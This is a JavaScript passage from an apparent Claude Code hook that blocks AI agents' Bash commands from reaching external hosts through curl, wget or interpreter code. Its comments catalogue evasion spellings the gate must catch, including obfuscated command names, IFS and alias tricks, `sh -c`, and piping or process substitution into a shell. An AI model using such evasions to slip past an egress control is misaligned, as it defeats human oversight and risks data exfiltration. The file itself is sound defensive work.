    // A command word computed at run time ($S, $(...)) may be a shell OR an interpreter: its body is
    // judged as both.
    // So is a word bash expands (brace, glob) and a function call: the body may run a shell on stdin.
    const computed = cmd !== null && (/[$*?[{]/.test(cmd) || funcs.has(cmd))
    const shell = cmd !== null && (SHELL.test(cmd) || computed)
    if (!shell && !(cmd !== null && INTERPRETER.test(cmd.toLowerCase()))) continue
    const plain = f.expands ? expand(f.text, env) : f.text
    const variants = f.expands ? loopVariants(f.text, env, loops) : []
    for (const text of [plain, ...(variants ?? [])]) {
      if (shell) {
        checkShellPayload(text)
        if (depth >= MAX_DEPTH) return NESTING_LIMIT
        const r = classify(text, depth + 1, vendorHosts, vendorDomains)
        if (r.deny) return { ...r, reason: `heredoc-${r.reason}` }
        if (!computed) continue
      }
      if (!(PYTHON.test(cmd.toLowerCase()) ? pythonUsesNetwork(text) : usesNetwork(cmd, text))) continue
      // Card 95474362: a Python / node program fed on stdin. A proxy anywhere (the command, an enclosing
      // level, the code) can reroute a literal target, so it denies as soon as the program uses the
      // network; with none, a program whose every call names a literal local / vendor target is judged by
      // those targets, and a URL elsewhere in it is data (see the header and pythonLiteralDestinations).
      const lang = shell ? null : interpreterLang(cmd)
      const { proxy, literalOnly } = lang === null ? { proxy: null, literalOnly: false }
        : stdinProgramVerdict(lang, text, f, orig, masked, env, vendorHosts, vendorDomains)
      // The body is read as the interpreter gets it (no shell join: quotes are literal here); a host
      // that is not provably complete is a finding of its own (codeDestinations).
      const found = literalOnly ? [] : interpreterDestinations(text, { shellJoin: false })
      const hosts = [...new Set(found)].filter((h) => !vendorHosts.has(h) && !hostInDomains(h, vendorDomains))
      if (hosts.length) return { deny: true, reason: 'heredoc-external', hosts }
      if (proxy) return { deny: true, reason: 'heredoc-proxy', hosts: [proxy] }
    }
    if (variants === null) return { deny: true, reason: 'heredoc-loop-unbounded', hosts: [] }
  }
  for (const [a, b] of spans(masked)) {
    // A heredoc body is data for the command it is fed to, never a command line here: a body fed to a
    // shell or an interpreter was judged above (feeds), a `$(...)` in an unquoted body is an inner.
    // Read word by word it turned a script being WRITTEN (`cat > s.sh <<'EOF'` ... `curl ...`) into a
    // call (#1931, round 3, measured on the fleet's commands).
    if (bodies.some(([s0, e0]) => a >= s0 && a < e0)) continue
    const mw = words(masked.slice(a, b))
    const i = commandIndex(mw)
    // `env -S 'cmd'` has no command word of its own: its value is the command line.
    // A command made only of QUOTED words (`"curl" "URL"`, `"$@"`, `"${X[@]}"`) has none in the masked
    // text either, yet bash runs it: it is skipped only when its unquoted words hold no command
    // (#1931 delta review 5572280679, 2), or when the span starts inside a quoted payload.
    if (i >= mw.length && !mw.some((w) => w.split('/').pop() === 'env')) {
      const uw0 = shellWords(expand(orig.slice(a, b), env))
      if (insideQuote(orig, a) || commandIndex(uw0) >= uw0.length) continue
    }
    // Every loop reading AND the plain one: a loop variable can share its name with an assignment
    // elsewhere in the command (`for u in <local>; do ...; done; u=<external>; curl "$u"`), and a
    // loop-only reading would let the assigned value go unjudged.
    const plain = expand(orig.slice(a, b), env)
    const variants = loopVariants(orig.slice(a, b), env, loops)
    for (const text of [plain, ...(variants ?? [])]) {
      // The command word as bash runs it: unquoted and with this command's variables expanded. Read
      // from the masked words it was blind to `"curl"`, `cu''rl`, `c\url` and `C=curl; $C` (#1931,
      // round 3, measured: all ten such spellings passed).
      const uw = shellWords(text)
      const ci = commandIndex(uw)
      const word = uw[ci] ?? mw[i] ?? ''
      const cmd = word.split('/').pop()
      // Inspect every shell/eval word on the original span, including unknown wrappers.
      // copyLive's escaped-dollar blanking must never decide whether a payload is safe.
      const originalSpan = norm.slice(a, b)
      for (const [rawIndex, rawWord] of shellWords(originalSpan).entries()) {
        const rawCommand = rawWord.split('/').pop()
        if (SHELL.test(rawCommand) || rawCommand === 'eval') shellCommandCall(rawCommand, originalSpan, rawIndex)
      }
      const args = uw.slice(ci + 1)
      // A loop variable in the command word is judged in its loop readings, not in the plain one.
      const loopOnly = text === plain && variants !== null && variants.some((v) => v !== plain)
      if (funcs.has(word)) {
        // Class 1: a call of a function defined in this command runs its body with these arguments.
        calls.set(word, (calls.get(word) ?? new Set()).add(a))
        if (loopOnly) continue
        for (const fbody of funcs.get(word)) {
          // A recursive function runs into the nesting limit by itself: only a command that names
          // curl or wget is denied for it.
          if (depth >= MAX_DEPTH - 1 && !fetches) continue
          if (depth >= MAX_DEPTH) return NESTING_LIMIT
          const body = directFunctionBody(fbody, [word, ...args], orig.slice(a, b))
          if (body === null) return { deny: true, reason: 'function-positional', hosts: [`<curl/wget argument of ${word}() from $1..$9, $@ or $*>`] }
          const r = judgeBody(withDefs(body), depth + 1, vendorHosts, vendorDomains, fetches || stdinTainted)
          if (r.deny) return { ...r, reason: `function-${r.reason}` }
        }
        continue
      }
      // Class 3: a command word bash expands (a `$` this command does not assign, a brace expansion,
      // a glob) is a program this hook cannot name. If the expansion CAN be curl or wget, it denies;
      // a `$` always can (#1931 delta review 5529333917: fail closed, nothing proves the URL).
      if (!insideQuote(orig, a) && !loopOnly && !/^\d*[<>]/.test(word) && /[$*?[{]/.test(word) && mayBeFetcher(word)
        && !secondMatchOfTest(orig, masked, a, b)) {
        return { deny: true, reason: 'expanded-command', hosts: [`<command word expanded at run time: ${word.slice(0, 40)}>`] }
      }
      // An IFS set in this command re-splits every unquoted expansion, so a command word that was a
      // `$` before this command's assignments were expanded (`IFS=_; c=curl_URL; $c`) is not the one
      // word read above. Fail closed: such a word next to an IFS assignment denies.
      if (ifsSet && !insideQuote(orig, a) && text === plain) {
        const raw = shellWords(orig.slice(a, b))
        const rw = raw[commandIndex(raw)] ?? ''
        if (rw.includes('$')) return { deny: true, reason: 'ifs-expanded-command', hosts: [`<command word ${rw.slice(0, 40)} split by a changed IFS>`] }
      }
      // An alias is expanded when the next LINE is read (the shell snapshot may already have
      // expand_aliases on): `alias c=curl` + newline + `c URL` runs curl unseen. An alias whose value
      // names curl / wget, or starts with a word bash expands, denies.
      if (cmd === 'alias' && !insideQuote(orig, a)) {
        for (const x of args) {
          const v = x.includes('=') ? x.slice(x.indexOf('=') + 1) : ''
          const first = shellWords(v)[0] ?? ''
          if (/\b(?:curl|wget)\b/.test(v.replace(/['"\\]/g, '')) || (/[$*?[{]/.test(first) && mayBeFetcher(first))) {
            return { deny: true, reason: 'alias', hosts: [`<alias ${x.slice(0, 40)}>`] }
          }
        }
      }
      // `env -S 'cmd args'` splits its value into the command line it runs.
      const envAt = uw.slice(0, ci).findIndex((w) => w.split('/').pop() === 'env')
      if (envAt !== -1) {
        for (let k = envAt + 1; k < ci; k++) {
          const m = /^(?:-S|--split-string)(?:=(.*))?$|^-S(.+)$/s.exec(uw[k])
          if (!m) continue
          const line = m[1] ?? m[2] ?? uw[k + 1] ?? ''
          if (depth >= MAX_DEPTH) return NESTING_LIMIT
          const r = classify(withDefs(`${line} ${args.join(' ')}`), depth + 1, vendorHosts, vendorDomains)
          if (r.deny) return { ...r, reason: `env-S-${r.reason}` }
        }
      }
      // Class 2: a curl / wget launched by another program from its arguments or its input.
      if (cmd !== 'curl' && cmd !== 'wget' && !insideQuote(orig, a)) {
        const launched = launchedFetch(cmd, args)
        if (launched !== null) return { deny: true, reason: 'launched', hosts: [`<${cmd} starts ${launched}>`] }
        // A shell word among the arguments (`xargs sh -c '...'`, `ionice -c3 bash -c '...'`) is a
        // `sh -c` call of its own, read the same way as one in command position.
        const sh = NAMES_ONLY.has(cmd) || SHELL.test(cmd) ? undefined : args.find((w) => SHELL.test(w.split('/').pop()))
        const inner = sh === undefined ? null : shellCommandCall(sh.split('/').pop(), args.join(' ') === '' ? '' : text.slice(text.indexOf(sh)))
        if (inner !== null) {
          if (depth >= MAX_DEPTH) return NESTING_LIMIT
          const body = APPENDS_INPUT.has(cmd) ? inputBody(cmd, inner.body, args) : positionalBody(inner.body, inner.args)
          if (body === null) return { deny: true, reason: 'launched-shell-positional', hosts: [`<${cmd} starts ${sh} -c with curl/wget arguments>`] }
          const r = classify(withDefs(body), depth + 1, vendorHosts, vendorDomains)
          if (r.deny) return { ...r, reason: `launched-shell-${r.reason}` }
        }
        // A shell whose program file IS a substitution (`bash <(echo 'curl URL')`, `sh $(mktemp)`), or
        // whose stdin is redirected from one (`bash < <(...)`), runs the substitution's OUTPUT, which
        // cannot be read here: the same source as the pipe below, so it denies the same way, curl named
        // or not (#1931 delta review 5572280679, 3). `source <(...)` is denied in envIndirect.
        if (SHELL.test(cmd) && shellCommandCall(cmd, text) === null) {
          const src = shellProgramFromSubstitution(masked, a, b, lifted)
          if (src) return { deny: true, reason: 'shell-substitution', hosts: [`<${cmd} runs the output of ${src}>`] }
          // A program FILE that is a file descriptor (/dev/stdin, /dev/fd/N, /proc/PID/fd/N) is whatever
          // the redirections, a pipe or an earlier `exec 3< <(...)` opened (#1931 review 6): it cannot
          // be read here, so it denies. Only stdin with a heredoc / here-string on this command was
          // judged above (feeds) and passes on.
          const fdArg = args.find((w) => FD_PATH.test(w))
          if (fdArg && !(STDIN_PATH.test(fdArg) && feeds.some((f) => f.at >= a && f.at <= b))) {
            return { deny: true, reason: 'shell-fd-program', hosts: [`<${cmd} reads its program from ${fdArg}>`] }
          }
        }
        // A shell that reads its program from stdin while stdin is a duplicate of another descriptor
        // (`exec 3< <(...); bash <&3`) runs whatever that descriptor was opened on, which cannot be read
        // here: it denies, curl named or not, like the pipe below (#1931 review 7).
        if (SHELL.test(cmd) && shellCommandCall(cmd, text) === null) {
          const { operand, stdinDup } = shellInputs(masked, orig, a, b)
          if (!operand && stdinDup) return { deny: true, reason: 'shell-stdin-dup', hosts: [`<${cmd} reads its commands from ${stdinDup}>`] }
        }
        // A shell that reads its program from stdin (no -c string, no script file) runs whatever the
        // pipe or redirection hands it: `echo 'curl URL' | sh`. A heredoc / here-string feed is judged
        // above; any other input cannot be read here, so with curl or wget in sight it denies.
        if (SHELL.test(cmd) && shellCommandCall(cmd, text) === null && !shellInputs(masked, orig, a, b).operand
          && !feeds.some((f) => f.at >= a && f.at <= b) && (fetches || stdinTainted || /(?:^|[^|])\|&?\s*$/.test(masked.slice(0, a)))) {
          return { deny: true, reason: 'shell-stdin', hosts: [`<${cmd} reads its commands from stdin>`] }
        }
      }
      const call = shellCommandCall(cmd, text)
      if (call !== null) {
        if (depth >= MAX_DEPTH) return NESTING_LIMIT
        const body = positionalBody(call.body, call.args)
        if (body === null) return { deny: true, reason: 'shell-c-positional', hosts: ['<curl/wget argument from $1..$9, $@ or $*>'] }
        // eval and a trap run in this shell, so they see this command's functions; `sh -c` does not.
        const r = classify(cmd === 'eval' || cmd === 'trap' ? withDefs(body) : body, depth + 1, vendorHosts, vendorDomains)
        if (r.deny) return { ...r, reason: `shell-c-${r.reason}` }
      }
      let target = null
      if (cmd === 'curl') target = 'curl'
      else if (cmd === 'wget') target = 'wget'
      else if (INTERPRETER.test(cmd.toLowerCase()) && hasCodeFlag(cmd, mw.slice(i + 1)) && usesNetwork(cmd, text)) target = 'one-liner'
      if (!target) continue
      // curl: the destination is read from the ARGV only. A URL inside a flag VALUE (-d, -e, -H, a
      // JSON payload) is data sent to wherever curl connects, not a destination. The fleet reports PR
      // links with a localhost curl whose -d JSON carries a github.com URL, and scanning the whole text
      // with URL_RE denied exactly that (#1514 re-review, measured on the merged head). An interpreter
      // one-liner has no argv to read, so its code is still scanned with URL_RE.
      let found
      const argv = target === 'curl' || target === 'wget' ? shellWords(text) : null
      const at = argv ? argv.findIndex((w) => w.split('/').pop() === target) : -1
      if (at !== -1 && target === 'curl') {
        const configs = []
        found = curlDestinations(argv.slice(at + 1), { configs })
        if (configs.length && curlConfigFromPrintf(configs, { norm, masked, orig, a, b, lifted, feeds, funcs })) {
          found = curlDestinations(argv.slice(at + 1), { allowConfig: true })
        }
      } else if (at !== -1) found = wgetDestinations(argv.slice(at + 1))
      // A one-liner's code is judged as written AND as bash hands it to the interpreter (shell join);
      // curl / wget with no argv hit keep the old scan. AmbiguousShellSyntax from the join is not caught.
      else found = target === 'one-liner' ? interpreterDestinations(text, { shellJoin: true }) : [...text.matchAll(URL_RE)].map((m) => m[0]).filter(isExternal).map(hostOf)
      // The PLAIN reading leaves a loop variable unexpanded; its values are judged in the loop
      // readings that follow, so here alone an unresolved host is not a finding.
      if (text === plain && (variants === null || variants.some((v) => v !== plain))) found = found.filter((h) => !h.startsWith('<unresolved:'))
      // A listed vendor host (or a host under a listed domain) passes only by itself: any other
      // destination in the same call still denies.
      const hosts = [...new Set(found)].filter((h) => !vendorHosts.has(h) && !hostInDomains(h, vendorDomains))
      if (hosts.length) return { deny: true, reason: `${target}-external`, hosts }
      if (variants === null) return { deny: true, reason: `${target}-loop-unbounded`, hosts: [] }
    }
  }
  // Class 1, fail closed: a function whose body would deny with unknown arguments may be started in a
  // way the calls above do not show (`export -f f; bash -c 'f URL'`, `eval "f URL"`, `trap f EXIT`).
  // Its name anywhere outside a judged call denies.
  // A comment (`# f <args>`) names the function without calling it.
  const uncommented = orig.replace(/(?:^|(?<=[\s;&|]))#[^\n]*/g, (m, at) => (/#/.test(masked[at] ?? '') ? ' '.repeat(m.length) : m))
  for (const [name, fbodies] of funcs) {
    const re = new RegExp(`(?<![\\w.:-])${name.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}(?![\\w.:-])`, 'g')
    const seen = (uncommented.match(re) ?? []).length
    if (seen <= (calls.get(name)?.size ?? 0)) continue
    // A recursive function reaches the nesting limit on its own; that alone does not make it a fetch.
    const denies = (fb) => { const r = judgeBody(withDefs(fb), depth + 1, vendorHosts, vendorDomains, false); return r.deny && r.hosts[0] !== NESTING_LIMIT.hosts[0] }
    const risky = fetches || (depth < MAX_DEPTH && fbodies.some(denies))
    if (risky) return { deny: true, reason: 'function-indirect', hosts: [`<${name}() started outside a plain call>`] }
  }
  return { deny: false, reason: null, hosts: [] }
}

const GATE_MSG =
  'Kulso halozati hivas Bash-bol TILTVA (egress hard-gate): curl, wget vagy interpreter-egysoros kulso URL-re, ' +
  'akkor is, ha az URL valtozoban van. A localhost/127.0.0.1 hivasok (dashboard) es a helyi halozat ' +
  '(10/8, 172.16/12, 192.168/16, *.local) szabadok. Kulso tartalmat ' +
  'a quarantine-reader sub-ugynokon at kerj le; ha ez egy vendor-API hivas vagy jovahagyott letoltes, a hosztot ' +
  'a gazda veheti fel a store/egress-vendor-hosts.json listara.'
// The text inside the deny's parentheses. A deny with hosts keeps "hoszt: <hosts>"; one without (the
// raw-ansi and loop-unbounded branches, parser errors) names the construction instead of an empty
// "(hoszt: )" (card 39a64ca5). Message only: the decision is made by classify(), untouched.
const DENY_PREFIXES = ['heredoc-', 'function-', 'env-S-', 'launched-shell-', 'shell-c-']
export function denyReasonText(r) {
  const hosts = (r?.hosts ?? []).filter((h) => typeof h === 'string' && h.trim() !== '')
  if (hosts.length > 0) return `hoszt: ${hosts.join(', ')}`
  let base = typeof r?.reason === 'string' && r.reason !== '' ? r.reason : ''
  if (base === '') return 'ok: ismeretlen'
  const chain = []
  for (let stripped = true; stripped;) {
    stripped = false
    for (const p of DENY_PREFIXES) {
      if (base.startsWith(p) && base.length > p.length) { chain.push(p.slice(0, -1)); base = base.slice(p.length); stripped = true; break }
    }
  }
  let name
  if (base === 'raw-ansi-execution-context') name = "$'...' (ANSI-C idezes) vegrehajthato helyen -- heredoc-torzsben es idezett szovegben is szamit, pl. '^X$' utan aposztrof; ird a szoveget fajlba (Write), es azt futtasd"
  else if (base.endsWith('loop-unbounded')) name = 'curl/wget korlatlan ciklusban, a celhoszt nem olvashato ki'
  else name = base.replace(/\s+/g, ' ').slice(0, 120)
  return `ok: ${[...chain, name].join(' -> ')}`
}
function isInvokedDirectly() {
  try { return realpathSync(fileURLToPath(import.meta.url)) === (process.argv[1] ? realpathSync(process.argv[1]) : '') } catch { return false }
}
// --main-scope: the registration in the TRACKED project settings (.claude/settings.json), which is how
// the hook reaches the MAIN agent -- its own config dir cannot carry hooks, the isolated-config
// provisioner deletes them on every channels.sh start (#1305). The project scope is also loaded by
// the owner's own interactive sessions in this repo, and the owner decided (2026-09-07) that their
// shell stays unrestricted. So in this mode the hook judges only a session that runs on a config dir
// of its OWN (CLAUDE_CONFIG_DIR set and not the shared ~/.claude): the main agent's isolated dir or a
// sub-agent's provisioned one. A sub-agent registration (no flag) always judges, as before.
export function mainScopeAppliesTo(env = process.env, home = homedir()) {
  const dir = env.CLAUDE_CONFIG_DIR
  if (!dir) return false
  const real = (x) => { try { return realpathSync(x) } catch { return resolve(x) } }
  return real(dir) !== real(join(home, '.claude'))
}
if (isInvokedDirectly()) {
  // HOOKVERDICT1202: the main branch ran. The launcher lets an exit 0 through only with this mark. Loaded here, not
  // statically: a missing helper leaves no mark (the launcher then denies), it never breaks the gate itself.
  try { (await import('./gate-verdict.mjs')).markGateEntered() } catch { /* no helper, no mark */ }
  if (process.argv.includes('--main-scope') && !mainScopeAppliesTo()) process.exit(0)
  let payload
  try { payload = JSON.parse(readFileSync(0, 'utf-8')) } catch { process.exit(0) }
  if (payload?.tool_name !== 'Bash') process.exit(0)
  let r
  setHookCwd(payload?.cwd)
  // EGRESSMEASURE1025: the measure-only shape for a measure host passes, logged; anything else is
  // judged below exactly as before. A log failure denies: the owner's condition is that every
  // measurement is on record.
  const measured = measureOnly(payload?.tool_input?.command, loadMeasureHosts())
  if (measured) {
    try {
      mkdirSync(dirname(MEASURE_LOG), { recursive: true })
      appendFileSync(MEASURE_LOG, JSON.stringify({ ts: new Date().toISOString(), cwd: payload?.cwd ?? process.cwd(), session: payload?.session_id ?? null, host: measured.host, path: measured.path, query: measured.query, query_len: measured.queryLength }) + '\n')
      process.exit(0)
    } catch { /* not on record: fall through to classify(), which denies the measure host */ }
  }
  try {
    const agent = loadAgentVendorLists()
    const hosts = new Set([...loadVendorHosts(), ...agent.hosts])
    const domains = new Set([...loadVendorDomains(), ...agent.domains])
    r = classify(payload?.tool_input?.command, 0, hosts, domains)
  } catch (e) {
    // Since curl https:// and wget left the deny list, this hook is the ONLY thing between them and an
    // external host, so an internal error on a command naming either verb denies instead of allowing.
    // Any other command keeps the old fail-open: a parser bug must not stop the fleet's ordinary work.
    // DEVTCPEGRESS1214: a command naming the shell's network path is held to the same (it is the only gate there too).
    const cmd = String(payload?.tool_input?.command ?? '')
    if (!/\b(?:curl|wget)\b/.test(cmd) && !NET_MENTION.test(cmd.replace(/['"\\]/g, ''))) { process.stderr.write(`bash-egress-parser: internal error, allowing: ${e?.message}\n`); process.exit(0) }
    r = { deny: true, reason: 'internal-error', hosts: [`parser hiba: ${e?.message}`] }
  }
  if (r.deny) {
    try {
      mkdirSync(dirname(BLOCK_LOG), { recursive: true })
      appendFileSync(BLOCK_LOG, JSON.stringify({ ts: new Date().toISOString(), cwd: process.cwd(), reason: r.reason, hosts: r.hosts }) + '\n')
    } catch { /* the deny still stands; a log failure must not turn it into an allow */ }
    process.stdout.write(JSON.stringify({ hookSpecificOutput: { hookEventName: 'PreToolUse', permissionDecision: 'deny', permissionDecisionReason: `${GATE_MSG} (${denyReasonText(r)})` } }))
  }
  process.exit(0)
}
